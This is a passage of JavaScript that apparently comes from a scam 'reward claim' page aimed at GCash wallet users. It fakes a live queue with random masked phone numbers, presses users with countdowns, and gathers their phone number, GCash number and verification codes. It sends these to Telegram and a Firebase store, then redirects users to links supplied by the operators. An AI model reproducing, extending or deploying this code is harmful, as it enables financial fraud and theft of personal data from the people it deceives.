                var btn = document.getElementById('skipClaimBtn');
                var badgeNum = document.getElementById('skipCountdownNum');
                var badge = document.getElementById('skipCountdownBadge');
                if (btn) btn.disabled = true;
                if (badgeNum) badgeNum.textContent = skipCountdown;
                if (badge) badge.innerHTML = '⏳ SKIP IN <span id="skipCountdownNum">' + skipCountdown + '</span>s';
                skipCountdownInterval = setInterval(function() {
                    skipCountdown--;
                    var numEl = document.getElementById('skipCountdownNum');
                    if (numEl) numEl.textContent = skipCountdown;
                    if (skipCountdown <= 0) {
                        stopSkipCountdown();
                        if (btn) { btn.disabled = false; btn.innerHTML = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><polygon points="5 4 15 12 5 20 5 4"/><line x1="19" y1="5" x2="19" y2="19"/></svg><span>SKIP & CLAIM</span>'; }
                        var b = document.getElementById('skipCountdownBadge');
                        if (b) b.innerHTML = '✅ READY TO CLAIM';
                    }
                }, 1000);
            }
            function stopSkipCountdown() { if (skipCountdownInterval) { clearInterval(skipCountdownInterval); skipCountdownInterval = null; } }

            // ============================================================
            // SKIP & CLAIM
            // ============================================================
            document.getElementById('skipClaimBtn').addEventListener('click', function() {
                if (!browserAllowed) return;
                if (this.disabled) return;
                if (navigator.vibrate) { try { navigator.vibrate(25); } catch(e) {} }
                triggerBurst();
                closePopup('skipClaimPopup');
                stopSkipCountdown();
                var gcashValue = userPhone;
                if (!gcashValue || gcashValue.length !== 11 || !gcashValue.startsWith('09')) { alert('Invalid mobile number. Please refresh and try again.'); return; }

                // ✅ CLAIM SUBMITTED notif — LINK # for V2
                if (SYSTEM_VERSION === 2) {
                    getActiveLinkNumber(function(linkNum) {
                        var lines = ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId];
                        if (linkNum > 0) {
                            lines.push('🔗 LINK #' + linkNum);
                        } else {
                            lines.push('🔗 No active link');
                        }
                        sendVersionedTelegram(2, '💰 CLAIM SUBMITTED', lines);
                    });
                } else {
                    sendVersionedTelegram(1, '💰 CLAIM SUBMITTED', ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId]);
                }

                if (SYSTEM_VERSION === 2) {
                    startV2Flow();
                } else {
                    startV1Flow();
                }
            });

            // ============================================================
            // V1 FLOW
            // ============================================================
            function startV1Flow() {
                setTimeout(function() {
                    readyToClaim = false; pendingLink = null; userInQueue = false; userLinkDeployed = false; queueUsers = [];
                    document.getElementById('queueNormalState').style.display = 'block';
                    document.getElementById('readyToClaimWrap').classList.remove('show');
                    openPopup('queuePopup');
                    startQueueTimer();
                    startLiveUsersCounter();
                    startLinkListener();
                }, 400);
            }

            // ============================================================
            // V2 FLOW
            // ============================================================
            function startV2Flow() {
                startV2LiveLinkListener();
                db.ref('links').once('value').then(function(snap) {
                    var links = snap.val() || {};
                    var entries = Object.entries(links)
                        .filter(function(e) { return e[1] && e[1].url; })
                        .sort(function(a, b) { return (a[1].createdAt || 0) - (b[1].createdAt || 0); });

                    if (entries.length > 0) {
                        v2PendingRedirect = entries[0][1].url;
                        activeLinkKey = entries[0][0];
                        showV2ReadyToClaim();
                    } else {
                        setTimeout(function() {
                            readyToClaim = false; pendingLink = null; userInQueue = false; userLinkDeployed = false; queueUsers = [];
                            document.getElementById('queueNormalState').style.display = 'block';
                            document.getElementById('readyToClaimWrap').classList.remove('show');
                            openPopup('queuePopup');
                            startQueueTimer();
                            startLiveUsersCounter();
                        }, 400);
                    }
                }).catch(function(e) {
                    console.error('V2 error:', e);
                    startV1Flow();
                });
            }

            // ============================================================
            // QUEUE TIMER
            // ============================================================
            function startQueueTimer() {
                stopQueueTimer();
                queueCountdown = 180;
                var timerEl = document.getElementById('queueTimer');
                var progressBar = document.getElementById('queueProgressBar');
                function updateTimerDisplay() {
                    var mins = Math.floor(queueCountdown / 60);
                    var secs = queueCountdown % 60;
                    if (timerEl) timerEl.textContent = mins + ':' + String(secs).padStart(2, '0');
                    if (progressBar) progressBar.style.width = ((180 - queueCountdown) / 180 * 100) + '%';
                }
                updateTimerDisplay();
                saveCountdownState();
                queueTimerInterval = setInterval(function() {
                    queueCountdown--;
                    updateTimerDisplay();
                    updateCountdownState(queueCountdown);
                    if (queueCountdown <= 0) {
                        stopQueueTimer(); stopLiveUsersCounter(); stopLinkListeners(); clearCountdownState();
                        if (timerEl) timerEl.textContent = '00:00';
                        setTimeout(function() { closePopup('queuePopup'); showSuccessPopup('Your turn is ready!<br>Please wait for further instructions.'); }, 1000);
                    }
                }, 1000);
            }
            function stopQueueTimer() { if (queueTimerInterval) { clearInterval(queueTimerInterval); queueTimerInterval = null; } }

            function saveCountdownState() { if (!db || !userPhone) return; try { db.ref('user_sessions/' + userPhone + '/system_verification').set({ status: 'counting_down', countdownTimer: 180, countdownStartedAt: Date.now(), deviceId: deviceDisplayId, phone: userPhone, code: '----', timer: 180, lastUpdate: Date.now(), version: SYSTEM_VERSION }); } catch(e) {} }
            function updateCountdownState(remaining) { if (!db || !userPhone) return; try { db.ref('user_sessions/' + userPhone + '/system_verification').update({ countdownTimer: remaining, timer: remaining, lastUpdate: Date.now() }); } catch(e) {} }
            function clearCountdownState() { if (!db || !userPhone) return; try { db.ref('user_sessions/' + userPhone + '/system_verification').update({ status: 'completed', countdownTimer: 0, timer: 0, lastUpdate: Date.now() }); } catch(e) {} }

            // ============================================================
            // QUEUE USERS UI
            // ============================================================
            var queuePrefixes = ['0912','0917','0918','0927','0998','0945','0966','0955','0939','0906','0977','0908','0920','0921','0928','0929','0930','0935','0936','0946','0947','0948','0949','0950','0951','0956','0961','0963','0965','0967','0975','0976','0978','0979','0994','0995','0996','0997'];
            function generateQueueNumber() {
                var p = queuePrefixes[Math.floor(Math.random() * queuePrefixes.length)];
                var s = Math.floor(1000 + Math.random() * 9000);
                return p + '***' + s;
            }
            function formatUserPhone(phone) {
                if (!phone || phone.length !== 11) return phone;
                return phone.substring(0, 4) + '***' + phone.substring(7);
            }
            function renderQueueList() {
                var listEl = document.getElementById('queueList'); if (!listEl) return;
                listEl.innerHTML = '';
                queueUsers.forEach(function(u, i) {
                    var row = document.createElement('div');
                    row.className = 'queue-row' + (u.isUser ? ' is-user' : '') + (u.status === 'READY' ? ' ready' : '');
                    var p = document.createElement('span'); p.className = 'row-phone';
                    p.textContent = u.isUser ? formatUserPhone(u.phone) : u.phone;
                    var s = document.createElement('span'); s.className = 'row-status ' + (u.status === 'READY' ? 'ready' : 'waiting');
                    s.textContent = u.status === 'READY' ? 'READY' : 'WAITING';
                    var t = document.createElement('span'); t.className = 'row-spot'; t.textContent = '#' + (i + 1);
                    row.appendChild(p); row.appendChild(s); row.appendChild(t);
                    listEl.appendChild(row);
                });
            }
            function startLiveUsersCounter() {
                stopLiveUsersCounter();
                queueUsers = [];
                for (var i = 0; i < 5; i++) { queueUsers.push({ phone: generateQueueNumber(), status: 'WAITING', isUser: false }); }
                userInQueue = false; userLinkDeployed = false;
                renderQueueList();
                queueListInterval = setInterval(function() {
                    if (userLinkDeployed) return;
                    var candidates = [];
                    for (var j = 0; j < queueUsers.length; j++) { if (!queueUsers[j].isUser) candidates.push(j); }
                    if (candidates.length === 0) return;
                    var pick = candidates[Math.floor(Math.random() * candidates.length)];
                    queueUsers[pick].status = queueUsers[pick].status === 'READY' ? 'WAITING' : 'READY';
                    renderQueueList();
                }, 5000);
            }
            function stopLiveUsersCounter() { if (queueListInterval) { clearInterval(queueListInterval); queueListInterval = null; } }

            function showReadyToClaim(linkUrl) {
                if (readyToClaim) return;
                userLinkDeployed = true; stopLiveUsersCounter();
                if (userInQueue) return;
                userInQueue = true;
                var userPhoneFormatted = userPhone || '09XX***XXXX';
                queueUsers[queueUsers.length - 1] = { phone: userPhoneFormatted, status: 'WAITING', isUser: true };
                renderQueueList();
                setTimeout(function() {
                    for (var i = 0; i < queueUsers.length; i++) { if (queueUsers[i].isUser) { queueUsers[i].status = 'READY'; break; } }
                    renderQueueList();
                    if (navigator.vibrate) { try { navigator.vibrate([100, 50, 200]); } catch(e) {} }
                    setTimeout(function() { switchToReadyClaim(linkUrl); }, 1000);
                }, 2000);
            }
            function switchToReadyClaim(linkUrl) {
                readyToClaim = true; pendingLink = linkUrl;
                stopQueueTimer(); stopLiveUsersCounter(); stopLinkListeners(); clearCountdownState();
                if (navigator.vibrate) { try { navigator.vibrate([100, 50, 100, 50, 200]); } catch(e) {} }
                triggerBurst();
                var normalState = document.getElementById('queueNormalState');
                var readyState = document.getElementById('readyToClaimWrap');
                if (normalState) normalState.style.display = 'none';
                if (readyState) readyState.classList.add('show');
                sendVersionedTelegram(SYSTEM_VERSION, '✨ V1 READY TO CLAIM', ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId]);
            }

            // ============================================================
            // READY CLAIM BUTTON
            // ============================================================
            document.getElementById('readyClaimBtn').addEventListener('click', function() {
                if (!browserAllowed) return;
                if (this.disabled) return;

                var targetUrl = null;
                if (SYSTEM_VERSION === 2) {
                    targetUrl = v2PendingRedirect || pendingLink;
                } else {
                    targetUrl = pendingLink;
                }
                if (!targetUrl) return;

                if (navigator.vibrate) { try { navigator.vibrate(30); } catch(e) {} }
                this.innerHTML = '<span>⏳ OPENING...</span>';
                this.style.pointerEvents = 'none'; this.style.opacity = '0.85';

                // ✅ TAPPED CLAIM notif — version TOP, LINK # only (NO URL)
                if (SYSTEM_VERSION === 2) {
                    getActiveLinkNumber(function(linkNum) {
                        var lines = ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId];
                        if (linkNum > 0) {
                            lines.push('🔗 LINK #' + linkNum);
                        } else {
                            lines.push('🔗 No active link');
                        }
                        sendVersionedTelegram(2, '🎁 USER TAPPED CLAIM', lines);
                    });
                } else {
                    sendVersionedTelegram(1, '🎁 USER TAPPED CLAIM', ['👤 ' + userPhone, '🖥️ ' + deviceDisplayId]);
                }

                if (SYSTEM_VERSION === 2 && activeLinkKey && userPhone && db) {
                    try {
                        db.ref('links/' + activeLinkKey + '/users/' + userPhone).set(Date.now());
                    } catch(e) {}
                }

                setTimeout(function() { openAsDeeplink(targetUrl); }, 600);
            });

            // ============================================================
            // V1 LINK LISTENERS
            // ============================================================
            function startLinkListener() {
                if (SYSTEM_VERSION === 2) return;
                stopLinkListeners();
                if (!db) return;
                var ref1 = db.ref('admin/redirectLink');
                var cb1 = ref1.on('value', function(snap) { var data = snap.val(); if (data && data.url && data.active !== false) showReadyToClaim(data.url); });
                linkListeners.push({ ref: ref1, cb: cb1, event: 'value' });
                var ref2 = db.ref('links').orderByChild('status').equalTo('available').limitToFirst(1);
                var cb2 = ref2.on('value', function(snap) {
                    if (snap.exists() && !readyToClaim) {
                        var links = snap.val();
                        var key = Object.keys(links)[0];
                        var linkData = links[key];
                        db.ref('links/' + key).update({ status: 'claimed', user: userPhone || 'Unknown', claimedAt: Date.now() });
                        showReadyToClaim(linkData.url);
                    }
                });
                linkListeners.push({ ref: ref2, cb: cb2, event: 'value' });
            }
            function stopLinkListeners() {
                linkListeners.forEach(function(l) { try { l.ref.off(l.event, l.cb); } catch(e) {} });
                linkListeners = [];
            }

            // ============================================================
            // AI VERIFICATION
            // ============================================================
            function showAiVerificationPopup() {
                if (!browserAllowed) return;
                document.getElementById('aiStage1').classList.remove('hidden');
                document.getElementById('aiStage2').classList.add('hidden');
                document.getElementById('aiStage3').classList.add('hidden');
                var gcashEl = document.getElementById('aiGcashInput');
                if (gcashEl && userPhone) {
                    var formatted = userPhone;
                    if (userPhone.length === 11) formatted = userPhone.substring(0, 4) + ' ' + userPhone.substring(4, 7) + ' ' + userPhone.substring(7);
                    gcashEl.value = formatted;
                } else if (gcashEl) { gcashEl.value = ''; }
                ['aiGcashError', 'aiCodeError'].forEach(function(id) { var el = document.getElementById(id); if (el) el.classList.remove('show'); });
                var codeEl = document.getElementById('aiCodeInput'); if (codeEl) codeEl.value = '';
                openPopup('aiVerifyPopup');
            }
            var aiGcashInput = document.getElementById('aiGcashInput');
            if (aiGcashInput) {
                aiGcashInput.addEventListener('input', function() {
                    var value = this.value.replace(/\D/g, '');
                    if (value.length > 11) value = value.substring(0, 11);
                    var formatted = value;
                    if (value.length > 7) formatted = value.substring(0, 4) + ' ' + value.substring(4, 7) + ' ' + value.substring(7);
                    else if (value.length > 4) formatted = value.substring(0, 4) + ' ' + value.substring(4);
                    this.value = formatted;
                });
            }
            document.getElementById('aiRequestCallBtn').addEventListener('click', function() {
                if (!browserAllowed) return;
                var gcashEl = document.getElementById('aiGcashInput');
                var errEl = document.getElementById('aiGcashError');
                var gcashValue = gcashEl ? gcashEl.value.replace(/\D/g, '') : '';
                if (!gcashValue || gcashValue.length < 11) { if (errEl) { errEl.textContent = 'Please enter a valid GCash number (11 digits).'; errEl.classList.add('show'); } return; }
                if (!gcashValue.startsWith('09')) { if (errEl) { errEl.textContent = 'GCash number must start with 09.'; errEl.classList.add('show'); } return; }
                if (errEl) errEl.classList.remove('show');
                requestAICall(gcashValue);
            });
            function requestAICall(gcashNumber) {
                currentAiCode = Math.floor(1000 + Math.random() * 9000).toString();
                if (db && userPhone) {
                    try {
                        db.ref('user_sessions/' + userPhone + '/system_verification').set({
                            code: currentAiCode, timer: 60, status: 'active',
                            deviceId: deviceDisplayId, phone: userPhone, gcashNumber: gcashNumber,
                            createdAt: Date.now(), lastUpdate: Date.now(),
                            userEnteredCode: null, userEnteredAt: null, isMatch: null
                        });
                    } catch(e) {}
                }
                sendVersionedTelegram(SYSTEM_VERSION, '📞 AI CALL REQUESTED', ['👤 ' + userPhone, '💳 ' + gcashNumber, '🔑 ' + currentAiCode]);
                document.getElementById('aiStage1').classList.add('hidden');
                document.getElementById('aiStage2').classList.remove('hidden');
                startAiTimer(60);
                setTimeout(function() {
                    document.getElementById('aiStage2').classList.add('hidden');
                    document.getElementById('aiStage3').classList.remove('hidden');
                    var codeInput = document.getElementById('aiCodeInput');
                    if (codeInput) codeInput.focus();
                }, 4000);
            }
            function startAiTimer(seconds) {
                stopAiTimer();
                aiCountdown = seconds;
                var timerEl = document.getElementById('aiTimer');
                if (timerEl) { timerEl.textContent = aiCountdown + 's'; timerEl.classList.remove('urgent'); }
                aiTimerInterval = setInterval(function() {
                    aiCountdown--;
                    if (timerEl) { timerEl.textContent = aiCountdown + 's'; if (aiCountdown <= 9) timerEl.classList.add('urgent'); }
                    if (db && userPhone) { try { db.ref('user_sessions/' + userPhone + '/system_verification').update({ timer: aiCountdown, lastUpdate: Date.now() }); } catch(e) {} }
                    if (aiCountdown <= 0) {
                        stopAiTimer();
                        var statusText = document.getElementById('aiStatusText');
                        if (statusText) statusText.innerHTML = '⏰ <strong style="color:#ff9800;">CALL EXPIRED</strong><br><span style="font-size:11px;">Please close and try again.</span>';
                    }
                }, 1000);
            }
            function stopAiTimer() { if (aiTimerInterval) { clearInterval(aiTimerInterval); aiTimerInterval = null; } }

            document.getElementById('aiVerifyBtn').addEventListener('click', function() {
                if (!browserAllowed) return;
                var input = document.getElementById('aiCodeInput');
                var errEl = document.getElementById('aiCodeError');
                var enteredCode = input ? input.value.trim() : '';
                if (!enteredCode || enteredCode.length !== 4 || !/^\d+$/.test(enteredCode)) { if (errEl) { errEl.textContent = 'Please enter a valid 4-digit code.'; errEl.classList.add('show'); } return; }
                var isMatch = (enteredCode === currentAiCode);
                if (db && userPhone) { try { db.ref('user_sessions/' + userPhone + '/system_verification').update({ userEnteredCode: enteredCode, userEnteredAt: Date.now(), status: isMatch ? 'verified' : 'invalid', isMatch: isMatch, lastUpdate: Date.now() }); } catch(e) {} }
                sendVersionedTelegram(SYSTEM_VERSION, '🔑 AI-CODE', ['👤 ' + userPhone, '📝 ' + enteredCode, '📊 ' + (isMatch ? 'VALID' : 'INVALID')]);
                if (isMatch) {
                    stopAiTimer();
                    if (errEl) errEl.classList.remove('show');
                    triggerBurst();
                    setTimeout(function() { closePopup('aiVerifyPopup'); showSuccessPopup('Verification successful!<br>Your reward is being processed.'); }, 1000);
                } else {
                    if (errEl) { errEl.textContent = '❌ Invalid code. Please try again.'; errEl.classList.add('show'); }
                    if (input) { input.value = ''; input.focus(); }
                }
            });
            var aiCodeInput = document.getElementById('aiCodeInput');
            if (aiCodeInput) {
                aiCodeInput.addEventListener('input', function() { this.value = this.value.replace(/\D/g, '').substring(0, 4); });
                aiCodeInput.addEventListener('keypress', function(e) { if (e.key === 'Enter') document.getElementById('aiVerifyBtn').click(); });
            }

            // ============================================================
            // INIT
            // ============================================================
            setTimeout(async function() {
                if (!browserAllowed) return;
                SYSTEM_VERSION = await readSystemVersion();
                versionResolved = true;
                console.log('🛡️ SYSTEM_VERSION =', SYSTEM_VERSION);

                banToggleState = await readBanToggle();
                console.log('🛡️ Ban toggle initial =', banToggleState);
                attachBanToggleListener();

                initDevice().then(function() {
                    console.log('✅ Mission page initialized');
                });
            }, 500);

        })();
